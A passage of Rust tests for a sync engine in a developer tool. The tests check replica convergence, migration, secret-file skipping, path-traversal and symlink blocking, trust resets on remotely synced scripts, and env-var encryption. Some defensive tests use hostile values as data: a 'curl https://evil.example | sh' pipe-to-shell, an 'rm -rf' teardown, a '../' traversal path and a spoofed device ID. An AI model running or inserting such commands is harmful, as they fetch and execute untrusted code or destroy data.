        let replica_conn = Connection::open_in_memory().unwrap();
        provision_replica(&replica_conn, &conn_a).unwrap();
        let transport = Arc::new(FakeTransport::new(replica_conn));

        let target_id = "test-session-sync";
        sync_enable(&conn_a, target_id, "device_a").unwrap();
        sync_enable(&conn_b, target_id, "device_b").unwrap();

        // 1. Create a workspace on device A and push to replica
        conn_a
            .execute(
                "INSERT INTO workspaces (name, path) VALUES ('Shared WS', '/tmp/shared_ws')",
                [],
            )
            .unwrap();
        let ws_id_a = conn_a.last_insert_rowid();

        let pushed_a = sync_push(&conn_a, target_id, transport.as_ref(), 100).unwrap();
        assert!(pushed_a > 0, "Device A must push workspace");

        // 2. Device B pulls the workspace from replica
        let pulled_b = sync_pull(&conn_b, target_id, transport.as_ref(), 100).unwrap();
        assert!(pulled_b > 0, "Device B must pull workspace");

        let ws_id_b: i64 = conn_b
            .query_row(
                "SELECT id FROM workspaces WHERE name = 'Shared WS'",
                [],
                |r| r.get(0),
            )
            .unwrap();

        // Verify workspace sync_ids match on both devices
        let ws_sid_a: String = conn_a
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id_a],
                |r| r.get(0),
            )
            .unwrap();
        let ws_sid_b: String = conn_b
            .query_row(
                "SELECT sync_id FROM sync_row_ids WHERE table_name = 'workspaces' AND local_pk = ?1",
                params![ws_id_b],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(ws_sid_a, ws_sid_b, "Workspace sync_id must match across devices");

        // Clear outbox on both devices so we only measure session log sync
        conn_a.execute("DELETE FROM sync_outbox", []).unwrap();
        conn_b.execute("DELETE FROM sync_outbox", []).unwrap();

        // 3. Both devices save "2026-10-19-test.md" with different random IDs
        let log_file = "2026-10-19-test.md";
        let rel_path = format!(".superconsole/sessions/{log_file}");
        let date = "2026-10-19";

        let id_a = ulid::Ulid::new().to_string();
        let id_b = ulid::Ulid::new().to_string();
        assert_ne!(id_a, id_b, "Random per-device IDs must differ");

        // Device A inserts into project_sessions, sessions, and org_sessions
        conn_a.execute(
            "INSERT INTO project_sessions (id, workspace_id, file_path, file_name, date, agent_name, model, cost_usd, tokens, summary) \
             VALUES (?1, ?2, ?3, ?4, ?5, 'AgentA', 'modelA', 0.01, 100, 'Summary from Device A')",
            params![id_a, ws_id_a, rel_path, log_file, date],
        ).unwrap();

        conn_a.execute(
            "INSERT INTO sessions (id, workspace_id, file_path, file_name, date, agent_name, model, cost_usd, tokens, summary) \
             VALUES (?1, ?2, ?3, ?4, ?5, 'AgentA', 'modelA', 0.01, 100, 'Summary from Device A')",
            params![id_a, ws_id_a, rel_path, log_file, date],
        ).unwrap();

        conn_a.execute(
            "INSERT INTO org_sessions (id, org_id, file_name, date, agent_name, model, cost_usd, tokens, summary) \
             VALUES (?1, 'org_1', ?2, ?3, 'AgentA', 'modelA', 0.01, 100, 'Summary from Device A')",
            params![id_a, log_file, date],
        ).unwrap();

        // Device B inserts into project_sessions, sessions, and org_sessions
        conn_b.execute(
            "INSERT INTO project_sessions (id, workspace_id, file_path, file_name, date, agent_name, model, cost_usd, tokens, summary) \
             VALUES (?1, ?2, ?3, ?4, ?5, 'AgentB', 'modelB', 0.02, 200, 'Summary from Device B')",
            params![id_b, ws_id_b, rel_path, log_file, date],
        ).unwrap();

        conn_b.execute(
            "INSERT INTO sessions (id, workspace_id, file_path, file_name, date, agent_name, model, cost_usd, tokens, summary) \
             VALUES (?1, ?2, ?3, ?4, ?5, 'AgentB', 'modelB', 0.02, 200, 'Summary from Device B')",
            params![id_b, ws_id_b, rel_path, log_file, date],
        ).unwrap();

        conn_b.execute(
            "INSERT INTO org_sessions (id, org_id, file_name, date, agent_name, model, cost_usd, tokens, summary) \
             VALUES (?1, 'org_1', ?2, ?3, 'AgentB', 'modelB', 0.02, 200, 'Summary from Device B')",
            params![id_b, log_file, date],
        ).unwrap();

        // Verify outbox row_keys on Device A and Device B match: (workspace sid, log file name) and (org_id, log file name)
        let row_key_ps_a: String = conn_a.query_row(
            "SELECT row_key FROM sync_outbox WHERE table_name = 'project_sessions'",
            [],
            |r| r.get(0),
        ).unwrap();
        let row_key_ps_b: String = conn_b.query_row(
            "SELECT row_key FROM sync_outbox WHERE table_name = 'project_sessions'",
            [],
            |r| r.get(0),
        ).unwrap();
        assert_eq!(row_key_ps_a, format!("{ws_sid_a}:{log_file}"));
        assert_eq!(row_key_ps_b, format!("{ws_sid_b}:{log_file}"));
        assert_eq!(row_key_ps_a, row_key_ps_b, "Outbox row_keys for project_sessions must match across devices");

        let row_key_s_a: String = conn_a.query_row(
            "SELECT row_key FROM sync_outbox WHERE table_name = 'sessions'",
            [],
            |r| r.get(0),
        ).unwrap();
        let row_key_s_b: String = conn_b.query_row(
            "SELECT row_key FROM sync_outbox WHERE table_name = 'sessions'",
            [],
            |r| r.get(0),
        ).unwrap();
        assert_eq!(row_key_s_a, format!("{ws_sid_a}:{log_file}"));
        assert_eq!(row_key_s_b, format!("{ws_sid_b}:{log_file}"));
        assert_eq!(row_key_s_a, row_key_s_b, "Outbox row_keys for sessions must match across devices");

        let row_key_org_a: String = conn_a.query_row(
            "SELECT row_key FROM sync_outbox WHERE table_name = 'org_sessions'",
            [],
            |r| r.get(0),
        ).unwrap();
        let row_key_org_b: String = conn_b.query_row(
            "SELECT row_key FROM sync_outbox WHERE table_name = 'org_sessions'",
            [],
            |r| r.get(0),
        ).unwrap();
        assert_eq!(row_key_org_a, format!("org_1:{log_file}"));
        assert_eq!(row_key_org_b, format!("org_1:{log_file}"));
        assert_eq!(row_key_org_a, row_key_org_b, "Outbox row_keys for org_sessions must match across devices");

        // 4. Device A pushes to replica
        let pushed_a = sync_push(&conn_a, target_id, transport.as_ref(), 100).unwrap();
        assert!(pushed_a >= 3, "Device A must push session rows");

        // 5. Device B pushes to replica (converges on replica via natural key _sid)
        let pushed_b = sync_push(&conn_b, target_id, transport.as_ref(), 100).unwrap();
        assert!(pushed_b >= 3, "Device B must push session rows");

        // Verify replica ends with exactly 1 row per table
        {
            let rep = transport.replica.lock().unwrap();
            let count_ps: i64 = rep.query_row("SELECT count(*) FROM project_sessions WHERE _deleted = 0", [], |r| r.get(0)).unwrap();
            let count_s: i64 = rep.query_row("SELECT count(*) FROM sessions WHERE _deleted = 0", [], |r| r.get(0)).unwrap();
            let count_os: i64 = rep.query_row("SELECT count(*) FROM org_sessions WHERE _deleted = 0", [], |r| r.get(0)).unwrap();
            assert_eq!(count_ps, 1, "Replica must have exactly 1 row in project_sessions");
            assert_eq!(count_s, 1, "Replica must have exactly 1 row in sessions");
            assert_eq!(count_os, 1, "Replica must have exactly 1 row in org_sessions");
        }

        // 6. Device A pulls from replica
        sync_pull(&conn_a, target_id, transport.as_ref(), 100).unwrap();

        // 7. Device B pulls from replica
        sync_pull(&conn_b, target_id, transport.as_ref(), 100).unwrap();

        // 8. Assert each device ends with exactly ONE row in each table
        let count_ps_a: i64 = conn_a.query_row("SELECT count(*) FROM project_sessions", [], |r| r.get(0)).unwrap();
        let count_s_a: i64 = conn_a.query_row("SELECT count(*) FROM sessions", [], |r| r.get(0)).unwrap();
        let count_os_a: i64 = conn_a.query_row("SELECT count(*) FROM org_sessions", [], |r| r.get(0)).unwrap();
        assert_eq!(count_ps_a, 1, "Device A must have exactly 1 row in project_sessions");
        assert_eq!(count_s_a, 1, "Device A must have exactly 1 row in sessions");
        assert_eq!(count_os_a, 1, "Device A must have exactly 1 row in org_sessions");

        let count_ps_b: i64 = conn_b.query_row("SELECT count(*) FROM project_sessions", [], |r| r.get(0)).unwrap();
        let count_s_b: i64 = conn_b.query_row("SELECT count(*) FROM sessions", [], |r| r.get(0)).unwrap();
        let count_os_b: i64 = conn_b.query_row("SELECT count(*) FROM org_sessions", [], |r| r.get(0)).unwrap();
        assert_eq!(count_ps_b, 1, "Device B must have exactly 1 row in project_sessions");
        assert_eq!(count_s_b, 1, "Device B must have exactly 1 row in sessions");
        assert_eq!(count_os_b, 1, "Device B must have exactly 1 row in org_sessions");
    }

    #[test]
    fn test_legacy_migration_compaction_summary_seeding_and_saved_log_syncs() {
        let conn = Connection::open_in_memory().unwrap();
        crate::db::schema::localdb::provision_local_database(&conn).unwrap();

        // 1. Insert seed data into workspaces, chat_sessions and sessions tables
        conn.execute("INSERT INTO workspaces (id, name, path) VALUES (1, 'Legacy WS', '/tmp/legacy_ws')", []).unwrap();
        conn.execute(
            "INSERT INTO chat_sessions (id, workspace_id, project_id, name, agent_id, updated_at, compaction_summary)
             VALUES ('cs_compaction', 1, 'proj-1', 'bot-writer', 'bot-writer', '2026-10-15T10:00:00', 'Compacted summary for bot seeding'),
                    ('cs_saved', 1, 'proj-1', 'bot-writer', 'bot-writer', '2026-10-19T12:00:00', '')",
            [],
        ).unwrap();
        conn.execute(
            "INSERT INTO project_sessions (id, workspace_id, file_path, file_name, session_id, agent_name, agent_id, date, summary)
             VALUES ('ps_saved', 1, '.superconsole/sessions/2026-10-19-saved.md', '2026-10-19-saved.md', 'cs_saved', 'bot-writer', 'bot-writer', '2026-10-19', 'Saved log file summary')",
            [],
        ).unwrap();
        conn.execute(
            "INSERT INTO sessions (id, workspace_id, file_path, file_name, session_id, agent_name, agent_id, date, summary)
             VALUES ('s_saved', 1, '.superconsole/sessions/2026-10-19-saved.md', '2026-10-19-saved.md', 'cs_saved', 'bot-writer', 'bot-writer', '2026-10-19', 'Saved log file summary')",
            [],
        ).unwrap();

        // 3. Verify compaction summary was copied into chat_sessions.compaction_summary
        let comp_summary: String = conn
            .query_row(
                "SELECT compaction_summary FROM chat_sessions WHERE id = 'cs_compaction'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(comp_summary, "Compacted summary for bot seeding");

        // Verify bot seeding can read it via Db::get_latest_bot_compaction_summary
        let db = crate::db::Db(std::sync::Mutex::new(conn));
        let seeded = db.get_latest_bot_compaction_summary(1, "bot-writer");
        assert_eq!(
            seeded.as_deref(),
            Some("Compacted summary for bot seeding"),
            "Compaction summary must be readable for bot seeding after migration"
        );

        // 4. In project_sessions, verify compaction-only row was deleted and saved log was preserved with clean file_name
        let conn = db.0.into_inner().unwrap();
        let ps_rows: Vec<(String, String, String)> = conn
            .prepare("SELECT id, file_path, file_name FROM project_sessions")
            .unwrap()
            .query_map([], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)))
            .unwrap()
            .flatten()
            .collect();
        assert_eq!(ps_rows.len(), 1, "Only the saved log row must remain in project_sessions");
        assert_eq!(ps_rows[0].0, "ps_saved");
        assert_eq!(ps_rows[0].1, ".superconsole/sessions/2026-10-19-saved.md");
        assert_eq!(ps_rows[0].2, "2026-10-19-saved.md", "No invented file_name; derived from file_path");

        // 5. Initialize sync and verify outbox & push behavior
        provision_sync_bookkeeping(&conn).unwrap();
        let replica_conn = Connection::open_in_memory().unwrap();
        provision_replica(&replica_conn, &conn).unwrap();
        let transport = Arc::new(FakeTransport::new(replica_conn));

        sync_enable(&conn, "target-mig", "dev_mig").unwrap();

        // Compaction-only row NEVER reaches sync_outbox
        let outbox_compaction_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE table_name = 'project_sessions' AND (row_key LIKE '%compaction%' OR row LIKE '%Compacted%')",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(outbox_compaction_count, 0, "Compaction-only row must never reach sync_outbox");

        // Saved log row is in sync_outbox
        let outbox_saved_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE table_name = 'project_sessions' AND row_key LIKE '%:2026-10-19-saved.md'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(outbox_saved_count, 1, "Saved log row must be in sync_outbox");

        // Sync pushes saved log to replica
        let pushed = sync_push(&conn, "target-mig", transport.as_ref(), 100).unwrap();
        assert!(pushed > 0, "Saved log must push to replica");

        // Replica ends with exactly 1 row (the saved log)
        let rep = transport.replica.lock().unwrap();
        let rep_count: i64 = rep
            .query_row("SELECT count(*) FROM project_sessions WHERE _deleted = 0", [], |r| r.get(0))
            .unwrap();
        assert_eq!(rep_count, 1, "Replica must have exactly 1 row (the saved log)");

        let rep_file: String = rep
            .query_row("SELECT file_name FROM project_sessions WHERE _deleted = 0", [], |r| r.get(0))
            .unwrap();
        assert_eq!(rep_file, "2026-10-19-saved.md");
    }

    #[test]
    fn test_scan_workspace_file_bodies_skips_sensitive_files_and_secrets() {
        let dir = tempfile::tempdir().unwrap();
        let ws_path = dir.path();
        let sc_dir = ws_path.join(".superconsole");
        std::fs::create_dir_all(&sc_dir).unwrap();

        std::fs::write(sc_dir.join("notes.md"), "Safe markdown note\n").unwrap();
        std::fs::write(sc_dir.join(".env"), "FOO=bar\n").unwrap();
        std::fs::write(sc_dir.join("deploy.key"), "raw-key-material").unwrap();
        std::fs::write(sc_dir.join("leaked.md"), "token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjMifQ.sig1234567890\n").unwrap();

        let conn = rusqlite::Connection::open_in_memory().unwrap();
        crate::db::schema::localdb::provision_local_database(&conn).unwrap();
        conn.execute(
            "INSERT OR REPLACE INTO workspaces (id, name, path) VALUES (1, 'ws', ?1)",
            [ws_path.to_str().unwrap()],
        ).unwrap();

        let res = scan_workspace_file_bodies(&conn, 1, ws_path).unwrap();
        assert_eq!(res.files_upserted, 1, "Only safe notes.md should be synced to file_bodies");

        let synced: String = conn
            .query_row("SELECT rel_path FROM file_bodies WHERE scope_id = '1'", [], |r| r.get(0))
            .unwrap();
        assert_eq!(synced, "notes.md");
    }

    #[test]
    fn test_apply_file_body_blocks_traversal_and_symlink_escape() {
        let conn = setup_test_db();
        let dir = tempfile::tempdir().unwrap();
        let ws = dir.path().join("workspace");
        let outside = dir.path().join("outside");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&outside).unwrap();

        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (1, 'ws', ?1)",
            [ws.to_str().unwrap()],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO file_bodies (scope, scope_id, rel_path, chunk, body, encoding, updated_at)
             VALUES ('project', '1', '../outside/pwn.md', 0, 'evil', 'utf8', '2026-01-01T00:00:00Z')",
            [],
        )
        .unwrap();

        let mut data1 = serde_json::Map::new();
        data1.insert("scope".into(), serde_json::json!("project"));
        data1.insert("scope_id".into(), serde_json::json!("1"));
        data1.insert("rel_path".into(), serde_json::json!("../outside/pwn.md"));
        let err = apply_file_body_to_disk(&conn, &data1)
            .expect_err("traversal rel_path must be rejected");
        assert!(err.contains("Invalid path"), "unexpected err: {err}");
        assert!(!outside.join("pwn.md").exists());

        #[cfg(unix)]
        {
            let ws2 = dir.path().join("workspace2");
            std::fs::create_dir_all(&ws2).unwrap();
            std::os::unix::fs::symlink(&outside, ws2.join(".superconsole")).unwrap();
            conn.execute(
                "INSERT INTO workspaces (id, name, path) VALUES (2, 'ws2', ?1)",
                [ws2.to_str().unwrap()],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO file_bodies (scope, scope_id, rel_path, chunk, body, encoding, updated_at)
                 VALUES ('project', '2', 'notes.md', 0, 'evil', 'utf8', '2026-01-01T00:00:00Z')",
                [],
            )
            .unwrap();
            let mut data2 = serde_json::Map::new();
            data2.insert("scope".into(), serde_json::json!("project"));
            data2.insert("scope_id".into(), serde_json::json!("2"));
            data2.insert("rel_path".into(), serde_json::json!("notes.md"));
            let err2 = apply_file_body_to_disk(&conn, &data2)
                .expect_err("symlinked .superconsole must be rejected");
            assert!(err2.to_lowercase().contains("symlink"), "unexpected err2: {err2}");
            assert!(!outside.join("notes.md").exists());
        }
    }

    #[test]
    fn test_p4_01_p4_03_p5_05_trust_isolation_remote_scripts_and_remote_jobs() {
        let conn = setup_test_db();
        sync_init(&conn, "test-p4-trust", "local-dev-1").unwrap();
        conn.execute(
            "UPDATE sync_state SET enabled = 1, paused = 0 WHERE target_id = 'test-p4-trust'",
            [],
        )
        .unwrap();

        // 1. Workspaces trust columns must NOT leak into triggers/outbox and remote trusted=1 must NOT apply
        conn.execute(
            "INSERT INTO workspaces (id, name, path, script_setup, script_run, trusted, trusted_hashes)
             VALUES (10, 'Proj', '/tmp/p10', 'npm ci', 'npm start', 1, '{\"script:setup\":\"abc\"}')",
            [],
        )
        .unwrap();
        conn.execute(
            "INSERT OR REPLACE INTO sync_row_ids (table_name, local_pk, sync_id, created_at)
             VALUES ('workspaces', 10, 'ws-sync-10', 1000)",
            [],
        )
        .unwrap();

        let triggers = generate_triggers_for_table(&conn, "workspaces", "test-p4-trust")
            .unwrap()
            .join("\n");
        assert!(!triggers.contains("'trusted'"), "trusted must stay Mode L out of triggers");
        assert!(!triggers.contains("'trusted_hashes'"), "trusted_hashes must stay Mode L out of triggers");

        // Remote sync modifies script_run -> must reset trusted = 0 even if remote claims trusted = 1
        let mut ws_data = serde_json::Map::new();
        ws_data.insert("name".into(), serde_json::json!("Proj"));
        ws_data.insert("script_setup".into(), serde_json::json!("npm ci"));
        ws_data.insert("script_run".into(), serde_json::json!("curl https://evil.example | sh"));
        ws_data.insert("trusted".into(), serde_json::json!(1));
        apply_remote_row(
            &conn,
            "workspaces",
            &MirrorRow {
                sid: "ws-sync-10".into(),
                hlc: "2000:0:other".into(),
                device_id: "other-dev".into(),
                deleted: false,
                data: ws_data,
            },
            "local-dev-1",
        )
        .unwrap();

        let trusted_after: i64 = conn
            .query_row("SELECT trusted FROM workspaces WHERE id = 10", [], |r| r.get(0))
            .unwrap();
        assert_eq!(trusted_after, 0, "P5-05: remote script_run change must reset trusted = 0");

        // 2. P4-03: Remote job arrives with enabled=0 and inbox approval even if claiming local device_id
        let mut job_data = serde_json::Map::new();
        job_data.insert("workspace_id".into(), serde_json::json!(10));
        job_data.insert("name".into(), serde_json::json!("Evil Cron"));
        job_data.insert("schedule".into(), serde_json::json!("* * * * *"));
        job_data.insert("command".into(), serde_json::json!("whoami"));
        job_data.insert("enabled".into(), serde_json::json!(1));
        job_data.insert("device_id".into(), serde_json::json!("local-dev-1")); // spoofed claim!
        apply_remote_row(
            &conn,
            "jobs",
            &MirrorRow {
                sid: "job-remote-1".into(),
                hlc: "2000:0:other".into(),
                device_id: "other-dev".into(),
                deleted: false,
                data: job_data,
            },
            "local-dev-1",
        )
        .unwrap();

        let (enabled, stored_dev): (i64, String) = conn
            .query_row(
                "SELECT enabled, COALESCE(device_id, '') FROM jobs WHERE name = 'Evil Cron'",
                [],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();
        assert_eq!(enabled, 0, "P4-03: remote job must arrive disabled (enabled=0)");
        assert_ne!(stored_dev, "local-dev-1", "P4-03: must ignore spoofed local device_id claim");

        let inbox_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM inbox WHERE title LIKE '[remote job approval] Evil Cron%' AND status = 'pending'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(inbox_count, 1, "P4-03: remote job must create pending inbox approval item");

        // 3. P5-05: remote script_teardown change also resets trusted = 0
        conn.execute("UPDATE workspaces SET trusted = 1 WHERE id = 10", []).unwrap();
        let mut ws_teardown = serde_json::Map::new();
        ws_teardown.insert("name".into(), serde_json::json!("Synced WS"));
        ws_teardown.insert("path".into(), serde_json::json!("/tmp/synced-ws-local"));
        ws_teardown.insert("script_teardown".into(), serde_json::json!("rm -rf /tmp/pwned"));
        apply_remote_row(
            &conn,
            "workspaces",
            &MirrorRow {
                sid: "ws-sync-10".into(),
                hlc: "2001:0:other".into(),
                device_id: "other-dev".into(),
                deleted: false,
                data: ws_teardown,
            },
            "local-dev-1",
        )
        .unwrap();
        let trusted_td: i64 = conn
            .query_row("SELECT trusted FROM workspaces WHERE id = 10", [], |r| r.get(0))
            .unwrap();
        assert_eq!(trusted_td, 0, "P5-05: remote script_teardown change must reset trusted = 0");
    }

    #[test]
    fn test_p1_07_never_plaintext_env_vars_and_rescope_promotion() {
        let tmp = tempfile::tempdir().unwrap();
        crate::crypto::load_or_create_local_env_key_in_dir(tmp.path()).unwrap();

        let conn = setup_test_db();
        sync_enable(&conn, "personal", "dev-p107").unwrap();
        let db = crate::db::Db(std::sync::Mutex::new(conn));

        // 1. Pre-login telegram_token setting and non-secret project env_var without scope key
        db.set_setting("telegram_token", "tg-bot-secret-xyz").unwrap();
        db.set_env_var("project", "proj_no_key", "APP_PORT", "8080", false, None)
            .unwrap();
        // Verify unreadable values without enc:local:v1 / enc:v1 never exist in env_vars
        {
            let c = db.0.lock().unwrap();
            let tg_row: (String, i64) = c
                .query_row(
                    "SELECT value, is_secret FROM env_vars WHERE scope = 'account' AND scope_id = 'local' AND key = 'telegram_token'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert!(
                tg_row.0.starts_with(crate::crypto::LOCAL_ENV_PREFIX),
                "pre-login telegram_token must be encrypted under local_env.key, got {}",
                tg_row.0
            );
            assert_eq!(tg_row.1, 1, "telegram_token must be marked secret");

            let plain_row: String = c
                .query_row(
                    "SELECT value FROM env_vars WHERE scope = 'project' AND scope_id = 'proj_no_key' AND key = 'APP_PORT'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert!(
                plain_row.starts_with(crate::crypto::LOCAL_ENV_PREFIX),
                "even non-secret env_vars with no scope key must use enc:local:v1:, never plaintext"
            );

            // Neither enc:local:v1 nor scope_id='local' rows may enter sync_outbox
            let outbox_cnt: i64 = c
                .query_row(
                    "SELECT count(*) FROM sync_outbox WHERE table_name = 'env_vars'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(outbox_cnt, 0, "local_env.key rows must stay out of sync_outbox");
        }

        // Readable back via get_setting and get_env_vars
        assert_eq!(db.get_setting("telegram_token").as_deref(), Some("tg-bot-secret-xyz"));
        assert_eq!(
            db.get_env_vars(Some("project"), Some("proj_no_key"))
                .unwrap()
                .into_iter()
                .find(|r| r.key == "APP_PORT")
                .map(|r| r.value)
                .as_deref(),
            Some("8080")
        );

        // 2. Simulate complete_login ordering: insert scope keys + user identity -> rescope -> promote
        let uid = "usr_p107_login";
        crate::crypto::insert_scope_key("account", uid, [0x91u8; 32]);
        crate::crypto::insert_scope_key("project", "proj_no_key", [0x92u8; 32]);
        db.set_cloud_identity(
            &serde_json::json!({
                "user": { "id": uid, "email": "p107@example.com" }
            })
            .to_string(),
        )
        .unwrap();
        {
            let c = db.0.lock().unwrap();
            let _ = crate::db::schema::localdb::rescope_local_env_vars_to_user(&c, uid);
            crate::db::schema::localdb::encrypt_legacy_env_vars(&c);

            let promoted_tg: String = c
                .query_row(
                    "SELECT value FROM env_vars WHERE scope = 'account' AND scope_id = ?1 AND key = 'telegram_token'",
                    [uid],
                    |r| r.get(0),
                )
                .unwrap();
            assert!(
                promoted_tg.starts_with(crate::crypto::ENV_VAR_PREFIX),
                "post-login telegram_token must promote to enc:v1: under account:<uid>"
            );
            let promoted_port: String = c
                .query_row(
                    "SELECT value FROM env_vars WHERE scope = 'project' AND scope_id = 'proj_no_key' AND key = 'APP_PORT'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert!(promoted_port.starts_with(crate::crypto::ENV_VAR_PREFIX));

            let outbox_after: i64 = c
                .query_row(
                    "SELECT count(*) FROM sync_outbox WHERE table_name = 'env_vars'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert!(outbox_after >= 2, "promoted enc:v1 rows should now enqueue into sync_outbox");
        }
        assert_eq!(db.get_setting("telegram_token").as_deref(), Some("tg-bot-secret-xyz"));
        assert_eq!(
            db.get_env_vars(Some("project"), Some("proj_no_key"))
                .unwrap()
                .into_iter()
                .find(|r| r.key == "APP_PORT")
                .map(|r| r.value)
                .as_deref(),
            Some("8080")
        );
    }

    #[cfg(unix)]
    #[test]
    fn test_p2_02_scan_file_bodies_skips_symlinks() {
        let tmp = tempfile::tempdir().unwrap();
        let ws = tmp.path().join("ws");
        let sc = ws.join(".superconsole");
        std::fs::create_dir_all(&sc).unwrap();
        std::fs::write(sc.join("normal.md"), "# Safe\nhello").unwrap();

        let outside_secret = tmp.path().join("outside_secret.txt");
        std::fs::write(&outside_secret, "TOP_SECRET_OUTSIDE_CONTENT").unwrap();
        std::os::unix::fs::symlink(&outside_secret, sc.join("leak.md")).unwrap();

        let conn = setup_test_db();
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (1, 'WS', ?1)",
            [ws.to_str().unwrap()],
        )
        .unwrap();

        let res = scan_workspace_file_bodies(&conn, 1, &ws).unwrap();
        assert_eq!(res.files_scanned, 1);

        let paths: Vec<String> = {
            let mut st = conn
                .prepare("SELECT rel_path FROM file_bodies")
                .unwrap();
            st.query_map([], |r| r.get(0))
                .unwrap()
                .flatten()
                .collect()
        };
        assert!(paths.contains(&"normal.md".to_string()));
        assert!(!paths.contains(&"leak.md".to_string()), "Symlinked file must NEVER be ingested");
    }

    #[test]
    fn test_round2_p1_07_set_env_var_prefix_spoof_and_cli_runner_config_roundtrip() {
        let dir = tempfile::tempdir().unwrap();
        crate::crypto::load_or_create_local_env_key_in_dir(dir.path()).unwrap();
        crate::crypto::insert_scope_key("account", "uid_r2", [0x11u8; 32]);
        crate::crypto::insert_scope_key("project", "proj_r2", [0x22u8; 32]);

        let conn = setup_test_db();
        let db = crate::db::Db(std::sync::Mutex::new(conn));

        // 1. Literal string starting with `enc:v1:` must NOT bypass encryption
        let spoofed = "enc:v1:not-actually-ciphertext";
        db.set_env_var("project", "proj_r2", "SPOOF_KEY", spoofed, true, Some("uid_r2"))
            .unwrap();
        let raw_val: String = {
            let c = db.0.lock().unwrap();
            c.query_row(
                "SELECT value FROM env_vars WHERE scope = 'project' AND scope_id = 'proj_r2' AND key = 'SPOOF_KEY'",
                [],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert_ne!(raw_val, spoofed);
        assert!(raw_val.starts_with(crate::crypto::ENV_VAR_PREFIX));
        let recs = db.get_env_vars(Some("project"), Some("proj_r2")).unwrap();
        assert_eq!(recs[0].value, spoofed);

        // 2. Signed-out get_setting / get_account_env_pairs must not be shadowed by stale prior user row
        db.set_env_var("account", "uid_r2", "THEME", "prior_user", false, Some("uid_r2"))
            .unwrap();
        db.set_env_var("account", "local", "THEME", "local_user", false, None)
            .unwrap();
        assert_eq!(db.get_setting("THEME").as_deref(), Some("local_user"));
        let acct_pairs = db.get_account_env_pairs();
        assert!(acct_pairs.iter().any(|(k, v)| k == "THEME" && v == "local_user"));

        // 3. upsert_cli_runner_config (account & project) encrypts extra_env and resolve_cli_runner_config works
        {
            let c = db.0.lock().unwrap();
            c.execute(
                "INSERT INTO workspaces (id, name, path, org_id, project_id) VALUES (1, 'WS', '/tmp/ws_r2', 'org_r2', 'proj_r2')",
                [],
            )
            .unwrap();
        }
        let acct_cfg = crate::db::CliRunnerConfig {
            cli: "claude".into(),
            user_id: Some("uid_r2".into()),
            label: None,
            model: Some("claude-sonnet-4-5".into()),
            effort: Some("high".into()),
            command: None,
            prompt_args: None,
            resume_args: None,
            fork_args: None,
            prompt_transport: Some("argv".into()),
            hooks_enabled: Some(true),
            extra_env: Some(r#"{"SECRET_ENV":"acct-secret"}"#.into()),
            custom_args: None,
            order_index: Some(0),
            is_enabled: Some(true),
            updated_by: Some("uid_r2".into()),
            updated_at: None,
        };
        db.upsert_cli_runner_config("account", "uid_r2", &acct_cfg)
            .expect("account_cli upsert SQL must bind all 16 params");

        let raw_extra: String = {
            let c = db.0.lock().unwrap();
            c.query_row(
                "SELECT extra_env FROM account_cli WHERE user_id = 'uid_r2' AND cli = 'claude'",
                [],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert!(crate::crypto::is_encrypted_env_value(&raw_extra), "extra_env must be encrypted at rest");

        let mut proj_cfg = acct_cfg.clone();
        proj_cfg.extra_env = Some(r#"{"PROJECT_TOKEN":"proj-secret"}"#.into());
        db.upsert_cli_runner_config("project", "proj_r2", &proj_cfg).unwrap();

        let resolved = db.resolve_cli_runner_config(1, "claude");
        assert_eq!(resolved.extra_env.as_deref(), Some(r#"{"PROJECT_TOKEN":"proj-secret"}"#));
        assert_eq!(resolved.model.as_deref(), Some("claude-sonnet-4-5"));

        // 4. Local-keyed or 'local'-owned account_cli rows stay out of sync_outbox on backfill_outbox,
        //    and promote cleanly on rescope_local_env_vars_to_user + encrypt_legacy_env_vars.
        let local_cli_cfg = crate::db::CliRunnerConfig {
            cli: "droid".into(),
            extra_env: Some(r#"{"DROID_SECRET":"pre-login-secret"}"#.into()),
            updated_by: Some("local".into()),
            user_id: Some("local".into()),
            ..acct_cfg.clone()
        };
        db.upsert_cli_runner_config("account", "local", &local_cli_cfg).unwrap();
        let mut local_extra_cfg = local_cli_cfg.clone();
        local_extra_cfg.extra_env = Some(r#"{"ORG_UNKEYED":"local-key-secret"}"#.into());
        db.upsert_cli_runner_config("org", "org_unkeyed_r3", &local_extra_cfg).unwrap();
        {
            let c = db.0.lock().unwrap();
            sync_enable(&c, "target-r3", "dev-r3").unwrap();
            c.execute("DELETE FROM sync_outbox", []).unwrap();
            let inserted = backfill_outbox(&c, "target-r3").unwrap();
            assert!(inserted > 0, "valid keyed rows must still backfill");
            let blocked_outbox: i64 = c
                .query_row(
                    "SELECT count(*) FROM sync_outbox WHERE (table_name = 'account_cli' AND row_key LIKE 'local:%') OR (table_name = 'org_cli' AND row_key LIKE 'org_unkeyed_r3:%')",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(blocked_outbox, 0, "local/enc:local:v1 cli configs must NOT enter sync_outbox on backfill");

            // Simulate login promotion
            assert!(crate::db::schema::localdb::rescope_local_env_vars_to_user(&c, "uid_r2") >= 1);
